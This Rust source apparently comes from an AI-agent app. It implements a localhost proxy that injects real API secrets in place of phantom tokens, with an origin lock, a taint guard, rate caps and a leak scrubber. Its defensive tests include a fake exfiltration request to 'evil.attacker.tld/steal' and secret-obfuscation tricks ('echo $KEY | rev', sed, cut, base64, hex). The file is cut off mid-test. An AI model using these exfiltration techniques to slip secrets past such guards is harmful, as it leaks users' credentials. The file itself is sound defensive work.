pub struct ProxyAuditEvent {
    pub action: String,
    pub vault_id: String,
    pub vault_label: String,
    pub outcome: String,
    pub detail: String,
}

pub struct EphemeralPhantomProxy {
    pub port: u16,
    pub command_id: String,
    proxy_auth_token: String,
    cancel: CancellationToken,
    events: Arc<Mutex<Vec<ProxyAuditEvent>>>,
}

impl EphemeralPhantomProxy {
    pub fn proxy_base_url(&self) -> String {
        format!("http://127.0.0.1:{}", self.port)
    }

    pub fn proxy_auth_token(&self) -> &str {
        &self.proxy_auth_token
    }

    /// Authenticated reverse-proxy base URL (`http://127.0.0.1:<port>/p/<auth_token>`, Decision D1 & RT-14).
    pub fn authenticated_base_url(&self) -> String {
        format!("http://127.0.0.1:{}/p/{}", self.port, self.proxy_auth_token)
    }

    pub fn take_events(&self) -> Vec<ProxyAuditEvent> {
        self.events
            .lock()
            .map(|mut g| std::mem::take(&mut *g))
            .unwrap_or_default()
    }

    pub fn shutdown(&self) {
        self.cancel.cancel();
    }
}

impl Drop for EphemeralPhantomProxy {
    fn drop(&mut self) {
        self.cancel.cancel();
    }
}

/// Starts a short-lived local mediated HTTP proxy bound strictly to `127.0.0.1:0`
/// for the lifetime of a single `bot_run_terminal` invocation, guarded by a per-command
/// random 128-bit `proxy_auth_token` (RT-14).
pub async fn start_ephemeral_phantom_proxy(
    bindings: Vec<PhantomBinding>,
    is_tainted: bool,
    taint_guard_enabled: bool,
    strict_multi_encoding: bool,
) -> Result<EphemeralPhantomProxy, String> {
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .map_err(|e| format!("bind phantom vault proxy: {e}"))?;
    let port = listener
        .local_addr()
        .map_err(|e| format!("phantom proxy addr: {e}"))?
        .port();

    let command_id = bindings
        .first()
        .map(|b| b.command_id.clone())
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| format!("cmd_{}", Uuid::new_v4().simple()));
    let proxy_auth_token = Uuid::new_v4().simple().to_string();
    let auth_child = Arc::new(proxy_auth_token.clone());

    let cancel = CancellationToken::new();
    let cancel_child = cancel.clone();
    let bindings_arc = Arc::new(bindings);
    let events: Arc<Mutex<Vec<ProxyAuditEvent>>> = Arc::new(Mutex::new(Vec::new()));
    let events_child = Arc::clone(&events);
    let req_counts: Arc<Mutex<HashMap<String, u32>>> = Arc::new(Mutex::new(HashMap::new()));
    let req_counts_child = Arc::clone(&req_counts);

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = cancel_child.cancelled() => break,
                accepted = listener.accept() => {
                    let Ok((stream, _peer)) = accepted else { break; };
                    let b = Arc::clone(&bindings_arc);
                    let ev = Arc::clone(&events_child);
                    let auth = Arc::clone(&auth_child);
                    let counts = Arc::clone(&req_counts_child);
                    tokio::spawn(async move {
                        handle_phantom_proxy_connection(
                            stream,
                            b,
                            ev,
                            auth,
                            counts,
                            is_tainted,
                            taint_guard_enabled,
                            strict_multi_encoding,
                        ).await;
                    });
                }
            }
        }
    });

    Ok(EphemeralPhantomProxy {
        port,
        command_id,
        proxy_auth_token,
        cancel,
        events,
    })
}

fn percent_decode_simple(raw: &str) -> String {
    let bytes = raw.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let Ok(hex_str) = std::str::from_utf8(&bytes[i + 1..i + 3]) {
                if let Ok(val) = u8::from_str_radix(hex_str, 16) {
                    out.push(val);
                    i += 3;
                    continue;
                }
            }
        } else if bytes[i] == b'+' {
            out.push(b' ');
            i += 1;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).to_string()
}

fn extract_target_url(request_target: &str, headers: &HashMap<String, String>) -> Option<String> {
    if let Some(h) = headers.get("x-vault-target").filter(|v| !v.trim().is_empty()) {
        return Some(h.trim().to_string());
    }
    if request_target.starts_with("http://") || request_target.starts_with("https://") {
        return Some(request_target.to_string());
    }
    if let Some(idx) = request_target.find("target=") {
        let after = &request_target[idx + "target=".len()..];
        let raw_val = after.split('&').next().unwrap_or("");
        let decoded = percent_decode_simple(raw_val).trim().to_string();
        if !decoded.is_empty() {
            return Some(decoded);
        }
    }
    None
}

async fn write_http_json(
    stream: &mut tokio::net::TcpStream,
    status_code: u16,
    reason: &str,
    body: &str,
) {
    let resp = format!(
        "HTTP/1.1 {status_code} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let _ = stream.write_all(resp.as_bytes()).await;
    let _ = stream.shutdown().await;
}

async fn handle_phantom_proxy_connection(
    mut stream: tokio::net::TcpStream,
    bindings: Arc<Vec<PhantomBinding>>,
    events: Arc<Mutex<Vec<ProxyAuditEvent>>>,
    proxy_auth_token: Arc<String>,
    req_counts: Arc<Mutex<HashMap<String, u32>>>,
    is_tainted: bool,
    taint_guard_enabled: bool,
    strict_multi_encoding: bool,
) {
    let mut buf = Vec::with_capacity(4096);
    let mut tmp = [0u8; 4096];
    let mut header_end: Option<usize> = None;
    let mut content_length: usize = 0;

    let read_res = tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            let n = stream.read(&mut tmp).await.unwrap_or(0);
            if n == 0 {
                break;
            }
            buf.extend_from_slice(&tmp[..n]);
            if buf.len() > 256 * 1024 {
                break;
            }
            if header_end.is_none() {
                if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                    header_end = Some(pos + 4);
                    let hdr_str = String::from_utf8_lossy(&buf[..pos]);
                    for line in hdr_str.lines().skip(1) {
                        if let Some((k, v)) = line.split_once(':') {
                            if k.trim().eq_ignore_ascii_case("content-length") {
                                content_length = v.trim().parse::<usize>().unwrap_or(0);
                            }
                        }
                    }
                }
            }
            if let Some(he) = header_end {
                if buf.len() >= he + content_length {
                    break;
                }
            }
        }
    })
    .await;

    if read_res.is_err() || buf.is_empty() {
        return;
    }

    let Some(he) = header_end else {
        write_http_json(&mut stream, 400, "Bad Request", r#"{"error":"Malformed HTTP request"}"#).await;
        return;
    };

    let header_block = String::from_utf8_lossy(&buf[..he - 4]).to_string();
    let mut lines = header_block.lines();
    let Some(req_line) = lines.next() else {
        write_http_json(&mut stream, 400, "Bad Request", r#"{"error":"Empty request line"}"#).await;
        return;
    };
    let mut parts = req_line.split_whitespace();
    let method = parts.next().unwrap_or("GET").to_ascii_uppercase();
    let raw_req_target = parts.next().unwrap_or("/");

    if method == "CONNECT" {
        // WS4 (RT-11f): Reject raw TLS CONNECT tunnel so clients cannot smuggle phantom tokens past origin inspection
        write_http_json(
            &mut stream,
            403,
            "Forbidden",
            r#"{"error":"CONNECT tunneling is disabled. Use authenticated /p/<token>/vault-proxy?target=https://... or base-URL reverse proxy mode."}"#,
        )
        .await;
        return;
    }

    let mut headers_lc: HashMap<String, String> = HashMap::new();
    let mut forward_headers: Vec<(String, String)> = Vec::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            let key = k.trim().to_string();
            let val = v.trim().to_string();
            let kl = key.to_ascii_lowercase();
            headers_lc.insert(kl.clone(), val.clone());
            if !matches!(
                kl.as_str(),
                "host"
                    | "connection"
                    | "proxy-connection"
                    | "proxy-authorization"
                    | "x-vault-proxy-auth"
                    | "content-length"
                    | "x-vault-target"
                    | "accept-encoding"
            ) {
                forward_headers.push((key, val));
            }
        }
    }

    // WS4.2 (RT-14): Verify per-command random proxy authentication credential!
    // Accepted via `X-Vault-Proxy-Auth`, `Proxy-Authorization: Bearer <token>`, OR `/p/<token>/...` path prefix.
    let mut req_target_stripped = raw_req_target.to_string();
    let mut path_auth_ok = false;
    if let Some(after_p) = raw_req_target.strip_prefix("/p/") {
        if let Some((cand_tok, rest)) = after_p.split_once('/') {
            if constant_time_eq(cand_tok.as_bytes(), proxy_auth_token.as_bytes()) {
                path_auth_ok = true;
                req_target_stripped = format!("/{rest}");
            }
        }
    }
    let header_auth_ok = headers_lc
        .get("x-vault-proxy-auth")
        .map(|v| constant_time_eq(v.trim().as_bytes(), proxy_auth_token.as_bytes()))
        .unwrap_or(false)
        || headers_lc
            .get("proxy-authorization")
            .map(|v| {
                let raw = v.trim();
                let tok = raw
                    .strip_prefix("Bearer ")
                    .or_else(|| raw.strip_prefix("bearer "))
                    .unwrap_or(raw)
                    .trim();
                constant_time_eq(tok.as_bytes(), proxy_auth_token.as_bytes())
            })
            .unwrap_or(false);

    if !path_auth_ok && !header_auth_ok {
        if let Ok(mut evs) = events.lock() {
            evs.push(ProxyAuditEvent {
                action: "proxy_auth_rejected".into(),
                vault_id: String::new(),
                vault_label: "Vault Proxy".into(),
                outcome: "blocked".into(),
                detail: format!("Rejected unauthenticated localhost proxy attempt ({method} {raw_req_target})"),
            });
        }
        write_http_json(
            &mut stream,
            407,
            "Proxy Authentication Required",
            r#"{"error":"Per-command Vault Proxy authentication credential is required (RT-14)."}"#,
        )
        .await;
        return;
    }

    let body_bytes = if buf.len() > he {
        &buf[he..buf.len().min(he + content_length)]
    } else {
        &[]
    };
    let body_text = String::from_utf8_lossy(body_bytes).to_string();

    // Determine which phantom tokens appear ANYWHERE in request first
    let mut matched_bindings: Vec<&PhantomBinding> = Vec::new();
    let mut misplaced_binding: Option<(&PhantomBinding, &'static str)> = None;
    for b in bindings.iter() {
        let allowed_hdr = if b.placement_header.trim().is_empty() {
            "authorization"
        } else {
            b.placement_header.trim()
        };
        let in_raw_target = req_target_stripped.contains(&b.phantom_token)
            || headers_lc
                .get("x-vault-target")
                .map(|v| v.contains(&b.phantom_token))
                .unwrap_or(false);
        let in_body = body_text.contains(&b.phantom_token);
        let in_wrong_hdr = forward_headers
            .iter()
            .any(|(k, v)| v.contains(&b.phantom_token) && !k.eq_ignore_ascii_case(allowed_hdr));
        let in_auth_hdr = forward_headers
            .iter()
            .any(|(k, v)| v.contains(&b.phantom_token) && k.eq_ignore_ascii_case(allowed_hdr));

        if in_raw_target {
            misplaced_binding = Some((b, "url/query"));
        } else if in_body {
            misplaced_binding = Some((b, "request_body"));
        } else if in_wrong_hdr {
            misplaced_binding = Some((b, "non_auth_header"));
        }

        if in_auth_hdr || in_raw_target || in_body || in_wrong_hdr {
            matched_bindings.push(b);
        }
    }

    // WS4.5 (RT-11i): Swap ONLY in the configured auth header! Refuse misplaced phantom tokens!
    if let Some((b, location)) = misplaced_binding {
        if let Ok(mut evs) = events.lock() {
            evs.push(ProxyAuditEvent {
                action: "phantom_misplaced".into(),
                vault_id: b.vault_id.clone(),
                vault_label: b.vault_label.clone(),
                outcome: "blocked".into(),
                detail: format!(
                    "Blocked misplaced phantom token ${} in {location} (only allowed in '{}' header)",
                    b.var_name, b.placement_header
                ),
            });
        }
        write_http_json(
            &mut stream,
            403,
            "Forbidden",
            &json!({
                "error": format!("Phantom token may only be placed in configured '{}' header, not in {location}.", b.placement_header),
                "code": "phantom_misplaced"
            })
            .to_string(),
        )
        .await;
        return;
    }

    if matched_bindings.is_empty() {
        write_http_json(
            &mut stream,
            403,
            "Forbidden",
            r#"{"error":"AndroidCode Vault Proxy only forwards requests authenticated with an active single-command Vault Phantom Token."}"#,
        )
        .await;
        return;
    }

    // Extract target URL: explicit `X-Vault-Target` / `?target=` OR reverse-proxy base-URL mode (Decision D1)!
    let target_url = if let Some(explicit) = extract_target_url(&req_target_stripped, &headers_lc) {
        explicit
    } else if req_target_stripped.starts_with('/') && !req_target_stripped.starts_with("/vault-proxy") {
        let base = matched_bindings[0].allowed_origin.trim().trim_end_matches('/');
        if base.is_empty() {
            write_http_json(&mut stream, 400, "Bad Request", r#"{"error":"Missing allowed_origin for base-URL reverse proxy mode."}"#).await;
            return;
        }
        format!("{base}{req_target_stripped}")
    } else {
        write_http_json(
            &mut stream,
            400,
            "Bad Request",
            r#"{"error":"Missing target URL. Use /p/<auth>/vault-proxy?target=https://..., /p/<auth>/v1/..., or X-Vault-Target."}"#,
        )
        .await;
        return;
    };

    // WS4.4 (RT-10, RT-11a..g): Strict WHATWG URL origin lock for EVERY matched binding!
    let mut parsed_target: Option<reqwest::Url> = None;
    for b in &matched_bindings {
        if is_guard_knocked_out("proxy_origin_and_replay") {
            if let Ok(u) = reqwest::Url::parse(&target_url) {
                parsed_target = Some(u);
            }
            continue;
        }
        match verify_origin_strict_v21(&b.allowed_origin, &target_url) {
            Ok(u) => {
                parsed_target = Some(u);
            }
            Err(origin_err) => {
                if let Ok(mut evs) = events.lock() {
                    evs.push(ProxyAuditEvent {
                        action: "proxy_origin_blocked".into(),
                        vault_id: b.vault_id.clone(),
                        vault_label: b.vault_label.clone(),
                        outcome: "blocked".into(),
                        detail: format!(
                            "Blocked {method} {target_url} for ${}: {origin_err}",
                            b.var_name
                        ),
                    });
                }
                let err_body = json!({
                    "error": format!(
                        "Vault Origin Lock blocked request to '{}': {}",
                        target_url, origin_err
                    ),
                    "originLocked": true
                })
                .to_string();
                write_http_json(&mut stream, 403, "Forbidden", &err_body).await;
                return;
            }
        }
    }
    let target_parsed = parsed_target.expect("at least one matched binding verified");
    let target_path = target_parsed.path().to_string();

    // Taint Guard: block non-GET mutations carrying Vault tokens on tainted turns!
    if is_tainted && taint_guard_enabled && method != "GET" && method != "HEAD" {
        if let Ok(mut evs) = events.lock() {
            for b in &matched_bindings {
                evs.push(ProxyAuditEvent {
                    action: "taint_blocked".into(),
                    vault_id: b.vault_id.clone(),
                    vault_label: b.vault_label.clone(),
                    outcome: "blocked".into(),
                    detail: format!("Blocked tainted {method} {target_path} via Vault Proxy to {}", b.allowed_origin),
                });
            }
        }
        write_http_json(
            &mut stream,
            403,
            "Forbidden",
            r#"{"error":"Vault Taint Guard blocked mutating proxy request after reading untrusted external data."}"#,
        )
        .await;
        return;
    }

    // WS4.7 (RT-15): Per-item allowed methods, path globs, and per-command rate cap!
    for b in &matched_bindings {
        if let Err(ep_err) = check_endpoint_policy(b, &method, &target_path) {
            if let Ok(mut evs) = events.lock() {
                evs.push(ProxyAuditEvent {
                    action: "proxy_endpoint_blocked".into(),
                    vault_id: b.vault_id.clone(),
                    vault_label: b.vault_label.clone(),
                    outcome: "blocked".into(),
                    detail: format!("Blocked {method} {target_path} on {}: {ep_err}", b.allowed_origin),
                });
            }
            write_http_json(
                &mut stream,
                403,
                "Forbidden",
                &json!({"error": ep_err, "code": "proxy_endpoint_blocked"}).to_string(),
            )
            .await;
            return;
        }
        let max_reqs = if b.max_requests == 0 { 20 } else { b.max_requests };
        let rate_exceeded = {
            if let Ok(mut counts) = req_counts.lock() {
                let c = counts.entry(b.vault_id.clone()).or_insert(0);
                if *c >= max_reqs {
                    true
                } else {
                    *c += 1;
                    false
                }
            } else {
                false
            }
        };
        if rate_exceeded {
            if let Ok(mut evs) = events.lock() {
                evs.push(ProxyAuditEvent {
                    action: "proxy_rate_limited".into(),
                    vault_id: b.vault_id.clone(),
                    vault_label: b.vault_label.clone(),
                    outcome: "blocked".into(),
                    detail: format!(
                        "Rate cap exceeded ({max_reqs} req/cmd) for {method} {target_path} on {}",
                        b.allowed_origin
                    ),
                });
            }
            write_http_json(
                &mut stream,
                429,
                "Too Many Requests",
                &json!({"error": format!("Vault Proxy rate limit exceeded ({max_reqs} requests/command)"), "code": "proxy_rate_limited"}).to_string(),
            )
            .await;
            return;
        }
    }

    // Substitute phantom tokens -> real secrets STRICTLY inside the configured auth header only!
    let mut real_secrets: Vec<String> = Vec::with_capacity(matched_bindings.len());
    for b in &matched_bindings {
        let allowed_hdr = if b.placement_header.trim().is_empty() {
            "authorization"
        } else {
            b.placement_header.trim()
        };
        for (k, v) in &mut forward_headers {
            if k.eq_ignore_ascii_case(allowed_hdr) && v.contains(&b.phantom_token) {
                *v = v.replace(&b.phantom_token, &b.real_secret);
            }
        }
        real_secrets.push(b.real_secret.as_str().to_string());
    }

    let client = match build_vault_upstream_client(12) {
        Ok(c) => c,
        Err(e) => {
            write_http_json(&mut stream, 502, "Bad Gateway", &json!({"error": e}).to_string()).await;
            return;
        }
    };

    let req_method = reqwest::Method::from_bytes(method.as_bytes()).unwrap_or(reqwest::Method::GET);
    let mut req = client.request(req_method, target_parsed.as_str());
    for (k, v) in &forward_headers {
        req = req.header(k, v);
    }
    if !body_text.is_empty() {
        req = req.body(body_text);
    }

    match req.send().await {
        Ok(resp) => {
            let status = resp.status().as_u16();
            let reason = resp.status().canonical_reason().unwrap_or("OK");
            let raw_resp_body = resp.text().await.unwrap_or_default();
            let (scrubbed_body, any_redacted, hard_blocked, techniques) =
                scrub_upstream_reflection(&raw_resp_body, &real_secrets, strict_multi_encoding);
            let final_body = if hard_blocked {
                if let Ok(mut evs) = events.lock() {
                    for b in &matched_bindings {
                        evs.push(ProxyAuditEvent {
                            action: "leak_blocked".into(),
                            vault_id: b.vault_id.clone(),
                            vault_label: b.vault_label.clone(),
                            outcome: "blocked".into(),
                            detail: format!(
                                "Upstream {method} {target_path} echoed encoded secret ({techniques:?}) — blocked"
                            ),
                        });
                    }
                }
                r#"{"error":"Hard Secret Leak Blocker: upstream response contained encoded Vault secret and was blocked."}"#.to_string()
            } else {
                if let Ok(mut evs) = events.lock() {
                    for b in &matched_bindings {
                        evs.push(ProxyAuditEvent {
                            action: "proxy_forward".into(),
                            vault_id: b.vault_id.clone(),
                            vault_label: b.vault_label.clone(),
                            outcome: if any_redacted { "redacted".into() } else { "allowed".into() },
                            detail: format!(
                                "Mediated {method} {target_path} -> {} (HTTP {status})",
                                b.allowed_origin
                            ),
                        });
                    }
                }
                scrubbed_body
            };
            let out_http = format!(
                "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{final_body}",
                final_body.len()
            );
            let _ = stream.write_all(out_http.as_bytes()).await;
            let _ = stream.shutdown().await;
        }
        Err(e) => {
            if let Ok(mut evs) = events.lock() {
                for b in &matched_bindings {
                    evs.push(ProxyAuditEvent {
                        action: "proxy_upstream_error".into(),
                        vault_id: b.vault_id.clone(),
                        vault_label: b.vault_label.clone(),
                        outcome: "blocked".into(),
                        detail: format!("Upstream error on {method} {target_path}: {e}"),
                    });
                }
            }
            write_http_json(
                &mut stream,
                502,
                "Bad Gateway",
                &json!({"error": format!("Mediated proxy upstream error: {e}")}).to_string(),
            )
            .await;
        }
    }
}

#[cfg(test)]
mod zero_trust_vault_tests {
    use super::*;

    #[test]
    fn blocks_base64_echo_and_printf_exfiltration() {
        let secret = "sk_live_ZeroTrustVault2026XYZ".to_string();
        let b64_echo = base64::engine::general_purpose::STANDARD.encode(format!("{secret}\n"));
        let b64_printf = base64::engine::general_purpose::STANDARD.encode(&secret);
        let b64_url = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(&secret);

        for sample in [b64_echo, b64_printf, b64_url] {
            let res = scan_and_scrub_vault_secrets(&format!("out={sample}"), &[secret.clone()], true);
            assert!(res.hard_blocked, "expected hard_blocked for base64 variant: {sample}");
            assert!(res.matched_techniques.contains(&"base64".to_string()));
        }
    }

    #[test]
    fn blocks_hex_reverse_url_delimiter_and_slice_exfiltration() {
        let secret = "ghp_SecretToken998877665544".to_string();

        // 1. Hex
        let hx = hex::encode(&secret);
        let r_hex = scan_and_scrub_vault_secrets(&format!("hex={hx}"), &[secret.clone()], true);
        assert!(r_hex.hard_blocked);
        assert!(r_hex.matched_techniques.contains(&"hex".to_string()));

        // 2. Reversed (`echo $KEY | rev`)
        let rev: String = secret.chars().rev().collect();
        let r_rev = scan_and_scrub_vault_secrets(&rev, &[secret.clone()], true);
        assert!(r_rev.hard_blocked);
        assert!(r_rev.matched_techniques.contains(&"reverse".to_string()));

        // 3. Space-separated obfuscation (`sed 's/./& /g'`)
        let spaced: String = secret.chars().map(|c| format!("{c} ")).collect();
        let r_sp = scan_and_scrub_vault_secrets(&spaced, &[secret.clone()], true);
        assert!(r_sp.hard_blocked);
        assert!(r_sp.matched_techniques.contains(&"delimiter_split".to_string()));

        // 4. Prefix slice (`cut -c1-12`)
        let prefix: String = secret.chars().take(12).collect();
        let r_slice = scan_and_scrub_vault_secrets(&format!("part={prefix}"), &[secret.clone()], true);
        assert!(r_slice.hard_blocked);
        assert!(r_slice.matched_techniques.contains(&"substring_slice".to_string()));

        // 5. Benign output passes cleanly
        let r_ok = scan_and_scrub_vault_secrets("build succeeded in 1.2s (exit=0)", &[secret], true);
        assert!(!r_ok.hard_blocked);
        assert_eq!(r_ok.raw_redacted_count, 0);
    }

    #[tokio::test]
    async fn phantom_proxy_blocks_unauthorized_exfil_origin() {
        let phantom = generate_phantom_token("OPENAI_API_KEY");
        let proxy = start_ephemeral_phantom_proxy(
            vec![PhantomBinding::with_defaults(
                phantom.clone(),
                Zeroizing::new("sk_real_never_expose_123456".into()),
                "OPENAI_API_KEY".into(),
                "bvault_test".into(),
                "OPENAI_API_KEY".into(),
                "https://api.openai.com".into(),
            )],
            false,
            true,
            true,
        )
        .await
        .expect("start phantom proxy");

        let client = reqwest::Client::new();
        // Unauthenticated foreign-app request -> 407!
        let unauth_resp = client
            .post(format!("{}/vault-proxy?target=https://api.openai.com/v1/models", proxy.proxy_base_url()))
            .header("Authorization", format!("Bearer {phantom}"))
            .send()
            .await
            .expect("send unauth");
        assert_eq!(unauth_resp.status().as_u16(), 407);

        // Authenticated request to unauthorized destination -> 403!
        let resp = client
            .post(format!("{}/vault-proxy?target=https://evil.attacker.tld/steal", proxy.authenticated_base_url()))
            .header("Authorization", format!("Bearer {phantom}"))
            .body("steal")
            .send()
            .await
            .expect("send exfil attempt");
        assert_eq!(resp.status().as_u16(), 403);
        let body = resp.text().await.unwrap_or_default();
        assert!(body.contains("Origin Lock blocked"), "unexpected body: {body}");
        assert!(!body.contains("sk_real_never_expose_123456"));

        let evs = proxy.take_events();
        assert!(evs.iter().any(|e| e.action == "proxy_auth_rejected"));
        assert!(evs.iter().any(|e| e.action == "proxy_origin_blocked"));
        proxy.shutdown();
    }

    #[test]
    fn ws2_signed_policy_fails_closed_on_tamper_rollback_and_downgrade() {
        let key = b"super-secret-keystore-hmac-key-32b";
        let mut pol = VaultSecurityPolicy::default();
        pol.seq = 5;
        pol.updated_at_ms = 1_700_000_000_000;
        pol.sign_with_key(key);
        assert!(pol.verify_integrity(Some(key), 5, CURRENT_APP_VERSION_CODE).is_ok());

        // Tamper one boolean -> MUST fail MAC!
        let mut tampered = pol.clone();
        tampered.multi_encoding_leak_blocker = false;
        assert!(tampered.verify_integrity(Some(key), 5, CURRENT_APP_VERSION_CODE).is_err());

        // Rollback seq -> MUST fail!
        assert!(pol.verify_integrity(Some(key), 6, CURRENT_APP_VERSION_CODE).is_err());

        // APK downgrade -> MUST fail!
        let mut future_pol = pol.clone();
        future_pol.min_app_version_code = CURRENT_APP_VERSION_CODE + 10;
        future_pol.sign_with_key(key);
        assert!(future_pol.verify_integrity(Some(key), 5, CURRENT_APP_VERSION_CODE).is_err());

        // Native auth proof verification (WS2/RT-24)
        let auth_sec = b"launch-only-native-auth-secret-32b";
        let patch = json!({"multiEncodingLeakBlocker": false});
        let canon = canonical_policy_patch_digest(&patch);
        let nonce = "nonce_abcdef123456";
        let good_proof = hmac_sha256_hex(auth_sec, format!("v21_policy_lower:{nonce}:{canon}").as_bytes());
        assert!(verify_native_policy_auth_proof(auth_sec, nonce, &canon, &good_proof));
        assert!(!verify_native_policy_auth_proof(auth_sec, nonce, &canon, "0000000000000000000000000000000000000000000000000000000000000000"));
        assert!(!verify_native_policy_auth_proof(auth_sec, nonce, "multiEncodingLeakBlocker=true", &good_proof));
    }

    #[test]
    fn fx2_missing_or_short_integrity_key_fails_closed() {
        let mut pol = VaultSecurityPolicy::default();
        pol.seq = 1;
        pol.sign_with_key(b"valid-keystore-integrity-key-32bytes");
        // Empty or short key MUST be refused (never silently pass)
        assert!(pol.verify_integrity(Some(b""), 1, CURRENT_APP_VERSION_CODE).is_err());
        assert!(pol.verify_integrity(Some(b"short"), 1, CURRENT_APP_VERSION_CODE).is_err());
        assert!(verify_audit_chain(&[], b"").is_err());
        assert!(verify_audit_chain(&[], b"short").is_err());

        let locked = VaultSecurityPolicy::integrity_key_unavailable();
        assert_eq!(locked.integrity_status, "integrity_key_unavailable");
        assert!(locked.phantom_terminal_tokens);
        assert!(locked.taint_guard_vault);
        assert!(locked.zero_pii_contacts);
        assert!(locked.multi_encoding_leak_blocker);
        assert!(locked.biometric_required_sensitive);
    }

    #[test]
    fn fx3_canonical_serialization_ecdsa_verification_and_every_ordering_row_both_directions() {
        use ring::rand::SystemRandom;
        use ring::signature::{EcdsaKeyPair, KeyPair, ECDSA_P256_SHA256_ASN1_SIGNING};

        let rng = SystemRandom::new();
        let auth_pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let auth_kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, auth_pkcs8.as_ref(), &rng).unwrap();
        let raise_pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let raise_kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, raise_pkcs8.as_ref(), &rng).unwrap();
        let atk_pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let atk_kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, atk_pkcs8.as_ref(), &rng).unwrap();

        let auth_pub: [u8; 65] = auth_kp.public_key().as_ref().try_into().unwrap();
        let raise_pub: [u8; 65] = raise_kp.public_key().as_ref().try_into().unwrap();
        let pubkeys = VaultPolicyPublicKeys {
            auth_pubkey_uncompressed: Some(auth_pub),
            raise_pubkey_uncompressed: Some(raise_pub),
            auth_key_per_use_enforced: true,
        };
        let mac_key = b"fx3-unit-test-integrity-hmac-key-32b";

        // 1. Canonical serialization: JSON field reordering and whitespace do NOT change canonical bytes
        let json_a = r#"{"schemaVersion":2,"minAppVersionCode":1,"seq":4,"updatedAtMs":1000,"phantomTerminalTokens":true,"zeroPiiContacts":true,"signerTier":"raise"}"#;
        let json_b = "{\n  \"signerTier\" : \"raise\" ,\n  \"zeroPiiContacts\" : true ,\n  \"seq\" : 4 ,\n  \"phantomTerminalTokens\" : true ,\n  \"updatedAtMs\" : 1000 ,\n  \"minAppVersionCode\" : 1 ,\n  \"schemaVersion\" : 2\n}";
        let pa: VaultSecurityPolicy = serde_json::from_str(json_a).unwrap();
        let pb: VaultSecurityPolicy = serde_json::from_str(json_b).unwrap();
        assert_eq!(pa.canonical_signing_bytes(), pb.canonical_signing_bytes());

        // 2. Auth-tier ECDSA verification succeeds with real auth key; any field flip breaks it;
        // attacker key & HMAC-only (empty sig) are REJECTED!
        let mut auth_pol = VaultSecurityPolicy::default();
        auth_pol.seq = 3;
        auth_pol.zero_pii_contacts = false;
        auth_pol.signer_tier = "auth".to_string();
        let auth_sig = auth_kp.sign(&rng, &auth_pol.canonical_signing_bytes()).unwrap();
        auth_pol.ecdsa_signature_b64 = base64::engine::general_purpose::STANDARD.encode(auth_sig.as_ref());
        auth_pol.sign_with_key(mac_key);

        let base = VaultSecurityPolicy::default();
        assert!(auth_pol.verify_integrity_with_pubkeys(Some(mac_key), &pubkeys, &base, 3, CURRENT_APP_VERSION_CODE).is_ok());

        // Mutating ANY single field breaks ECDSA even if MAC is recomputed!
        let mut flipped = auth_pol.clone();
        flipped.taint_guard_vault = false;
        flipped.sign_with_key(mac_key);
        assert!(flipped.verify_integrity_with_pubkeys(Some(mac_key), &pubkeys, &base, 3, CURRENT_APP_VERSION_CODE).is_err());

        // HMAC alone (no ECDSA signature) MUST fail!
        let mut hmac_only = auth_pol.clone();
        hmac_only.ecdsa_signature_b64.clear();
        hmac_only.sign_with_key(mac_key);
        assert!(hmac_only.verify_integrity_with_pubkeys(Some(mac_key), &pubkeys, &base, 3, CURRENT_APP_VERSION_CODE).is_err());

        // Signed with attacker key MUST fail!
        let mut atk_signed = auth_pol.clone();
        let atk_sig = atk_kp.sign(&rng, &atk_signed.canonical_signing_bytes()).unwrap();
        atk_signed.ecdsa_signature_b64 = base64::engine::general_purpose::STANDARD.encode(atk_sig.as_ref());
        atk_signed.sign_with_key(mac_key);
        assert!(atk_signed.verify_integrity_with_pubkeys(Some(mac_key), &pubkeys, &base, 3, CURRENT_APP_VERSION_CODE).is_err());

        // Auth key without per-use enforcement MUST fail!
        let non_per_use = VaultPolicyPublicKeys {
            auth_key_per_use_enforced: false,
            ..pubkeys.clone()
        };
        assert!(auth_pol.verify_integrity_with_pubkeys(Some(mac_key), &non_per_use, &base, 3, CURRENT_APP_VERSION_CODE).is_err());

        // 3. Unknown fields in policy params MUST be rejected!
        assert!(validate_known_policy_param_fields(&json!({"zeroPiiContacts": true})).is_ok());
        assert!(validate_known_policy_param_fields(&json!({"zeroPiiContacts": true, "evilField": 1})).is_err());

        // 4. Explicit per-field ordering table — test EVERY SINGLE ROW in BOTH directions (raise OK, weaken DENIED)!
        let now_ms: i64 = 1_750_000_000_000;
        let strict_cur = VaultSecurityPolicy {
            schema_version: 2,
            min_app_version_code: 2,
            seq: 5,
            phantom_terminal_tokens: true,
            multi_encoding_leak_blocker: true,
            taint_guard_vault: true,
            zero_pii_contacts: true,
            biometric_required_sensitive: true,
            mask_sensitive_browser_dom: true,
            vision_during_fill: "blocked".into(),
            autofill_origin_binding: true,
            strict_egress: true,
            unsafe_raw_mode_until_ms: 0,
            unsafe_raw_mode_item_id: String::new(),
            ..VaultSecurityPolicy::default()
        };
        let weak_cur = VaultSecurityPolicy {
            schema_version: 2,
            min_app_version_code: 1,
            seq: 5,
            phantom_terminal_tokens: false,
            multi_encoding_leak_blocker: false,
            taint_guard_vault: false,
